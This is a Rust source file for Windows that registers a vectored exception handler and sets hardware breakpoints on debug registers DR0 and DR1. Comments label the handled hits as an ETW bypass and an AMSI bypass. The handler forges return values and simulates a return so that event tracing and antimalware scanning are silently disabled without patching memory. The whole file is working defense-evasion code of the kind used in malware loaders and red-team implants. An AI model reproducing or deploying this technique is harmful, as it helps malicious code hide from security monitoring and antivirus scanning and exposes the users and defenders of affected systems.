use std::ffi::c_void;
use windows_sys::Win32::System::Threading::{GetCurrentThread, GetThreadContext, SetThreadContext, CONTEXT};

#[link(name = "kernel32")]
extern "system" {
    fn AddVectoredExceptionHandler(
        first: u32,
        handler: Option<unsafe extern "system" fn(*mut c_void) -> i32>,
    ) -> *mut c_void;
    fn RemoveVectoredExceptionHandler(handle: *mut c_void) -> u32;
}

const EXCEPTION_SINGLE_STEP: u32 = 0x80000004;
const EXCEPTION_CONTINUE_EXECUTION: i32 = -1;
const EXCEPTION_CONTINUE_SEARCH: i32 = 0;

// x86_64 CONTEXT offsets
const CTX_RAX_OFFSET: usize = 0x078;
const CTX_RIP_OFFSET: usize = 0x0F8;
const CTX_RSP_OFFSET: usize = 0x098;
const CTX_DR0_OFFSET: usize = 0x048;
const CTX_DR1_OFFSET: usize = 0x050;
const CTX_DR7_OFFSET: usize = 0x070;

static mut VEH_HANDLE: *mut c_void = std::ptr::null_mut();

#[derive(Clone, Copy)]
pub enum HardwareBreakpoint {
    Dr0,
    Dr1,
}

pub fn install_veh() {
    unsafe {
        if VEH_HANDLE.is_null() {
            VEH_HANDLE = AddVectoredExceptionHandler(1, Some(veh_handler));
        }
    }
}

pub fn remove_veh() {
    unsafe {
        if !VEH_HANDLE.is_null() {
            RemoveVectoredExceptionHandler(VEH_HANDLE);
            VEH_HANDLE = std::ptr::null_mut();
        }
    }
}

pub fn set_hw_bp(reg: HardwareBreakpoint, addr: usize) -> bool {
    unsafe {
        let thread = GetCurrentThread();
        let mut ctx: CONTEXT = std::mem::zeroed();
        ctx.ContextFlags = 0x100010; // CONTEXT_DEBUG_REGISTERS
        
        if GetThreadContext(thread, &mut ctx) == 0 {
            return false;
        }

        match reg {
            HardwareBreakpoint::Dr0 => {
                ctx.Dr0 = addr as u64;
                ctx.Dr7 |= 1; // Enable Dr0 local
            }
            HardwareBreakpoint::Dr1 => {
                ctx.Dr1 = addr as u64;
                ctx.Dr7 |= 4; // Enable Dr1 local
            }
        }

        SetThreadContext(thread, &ctx) != 0
    }
}

unsafe extern "system" fn veh_handler(info: *mut c_void) -> i32 {
    let ptrs = info as *const [*mut u8; 2];
    let record_ptr = (*ptrs)[0];
    let context_ptr = (*ptrs)[1];

    if record_ptr.is_null() || context_ptr.is_null() {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    let exception_code = *(record_ptr as *const u32);

    if exception_code == EXCEPTION_SINGLE_STEP {
        let rip = *(context_ptr.add(CTX_RIP_OFFSET) as *const u64);
        let dr0_val = *(context_ptr.add(CTX_DR0_OFFSET) as *const u64);
        let dr1_val = *(context_ptr.add(CTX_DR1_OFFSET) as *const u64);

        // ETW bypass hit
        if rip == dr0_val && dr0_val != 0 {
            *(context_ptr.add(CTX_RAX_OFFSET) as *mut u64) = 0; // Return success
            
            // Simulate RET
            let rsp = *(context_ptr.add(CTX_RSP_OFFSET) as *const u64);
            let ret_addr = *(rsp as *const u64);
            *(context_ptr.add(CTX_RIP_OFFSET) as *mut u64) = ret_addr;
            *(context_ptr.add(CTX_RSP_OFFSET) as *mut u64) = rsp + 8;
            
            return EXCEPTION_CONTINUE_EXECUTION;
        }
        
        // AMSI bypass hit
        if rip == dr1_val && dr1_val != 0 {
            *(context_ptr.add(CTX_RAX_OFFSET) as *mut u64) = 0x80070057; // E_INVALIDARG
            
            // Simulate RET
            let rsp = *(context_ptr.add(CTX_RSP_OFFSET) as *const u64);
            let ret_addr = *(rsp as *const u64);
            *(context_ptr.add(CTX_RIP_OFFSET) as *mut u64) = ret_addr;
            *(context_ptr.add(CTX_RSP_OFFSET) as *mut u64) = rsp + 8;
            
            return EXCEPTION_CONTINUE_EXECUTION;
        }

        // If we hit a breakpoint we didn't set, clear flags and continue
        let dr7 = context_ptr.add(CTX_DR7_OFFSET) as *mut u64;
        *dr7 &= !0x55u64; // Clear local enable bits
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    EXCEPTION_CONTINUE_SEARCH
}
